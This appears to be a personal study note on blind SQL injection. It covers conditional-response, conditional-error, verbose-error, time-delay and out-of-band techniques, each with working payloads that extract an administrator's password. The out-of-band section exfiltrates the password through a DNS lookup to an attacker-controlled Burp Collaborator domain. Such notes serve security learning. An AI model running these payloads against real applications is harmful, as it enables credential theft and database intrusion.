- Blind = the response shows nothing from the query — no results, no DB errors — so UNION attacks don't work here
- 4 techniques, pick based on what the app actually reveals

---
## 1. Conditional Responses (app behaves differently based on query result)
- App shows a different message/behavior depending on whether the query returned data (e.g. "Welcome back" cookie check)

```bash 
...xyz' AND '1'='1 -> triggers the "different" response (true)  
...xyz' AND '1'='2 -> normal response (false)
```

- Extract data one character at a time with `SUBSTRING`:
```sql
xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username='Administrator'),1,1) > 'm
```

- Binary search the character (`> 'm'`, `> 't'`, narrow down) until equality confirms it: `... = 's'`
- `SUBSTRING` is called `SUBSTR` on some databases 
- Full reference: [[SQL Injection Cheat Sheet]]

---
## 2. Conditional Errors (response never changes — but we can force a DB error)
- Use `CASE` to make the query only error when our condition is TRUE
```sql
xyz' AND (SELECT CASE WHEN (1=2) THEN 1/0 ELSE 'a' END)='a     -- no error (false)
xyz' AND (SELECT CASE WHEN (1=1) THEN 1/0 ELSE 'a' END)='a     -- divide-by-zero error (true)
```

- Same character-by-character extraction as method 1, just use the error/no-error signal instead of message difference:

```sql
xyz' AND (SELECT CASE WHEN (Username='Administrator' AND SUBSTRING(Password,1,1)>'m') THEN 1/0 ELSE 'a' END FROM Users)='a
```

---
## 3. Verbose Error Messages (DB leaks data directly in the error text)
- A misconfigured DB sometimes echoes the actual query or data in its error — check what a single `'` reveals first, it often shows the exact query structure
- Force a type-conversion error to leak a value directly:
```sql
CAST((SELECT example_column FROM example_table) AS int)
```

- `CAST`ing a string to `int` fails with an error that often INCLUDES the string value itself — turns a blind vuln into a visible one
- Useful when a character limit blocks the conditional-response technique (this gets the whole value in one shot, not character by character)

---
## 4. Time Delays (no error shows either — but timing still leaks truth)
```sql
'; IF (1=2) WAITFOR DELAY '0:0:10'--     -- no delay (false)
'; IF (1=1) WAITFOR DELAY '0:0:10'--     -- 10 sec delay (true)
```

- `WAITFOR DELAY` syntax is MSSQL-specific, other DBs have their own 
- Character-by-character extraction, same pattern:
```sql
'; IF (SELECT COUNT(Username) FROM Users WHERE Username='Administrator' AND SUBSTRING(Password,1,1)>'m') = 1 WAITFOR DELAY '0:0:5'--
```

---
## 5. Out-of-Band / OAST (when NOTHING in the response or timing changes — fully async query)
- Trigger a DNS lookup to a domain we control (Burp Collaborator generates one)
```sql
'; exec master..xp_dirtree '//<our-subdomain>.burpcollaborator.net/a'--
```

- Can exfiltrate data directly in the lookup itself, not just true/false:
```sql
'; declare @p varchar(1024); set @p=(SELECT password FROM users WHERE username='Administrator'); exec('master..xp_dirtree "//'+@p+'.<subdomain>.burpcollaborator.net/a"')--
```

- The captured DNS query literally contains the password as a subdomain label: `S3cure.<subdomain>.burpcollaborator.net`
- Most powerful of the 4 — works even when the others don't, and often the easier path even when they DO work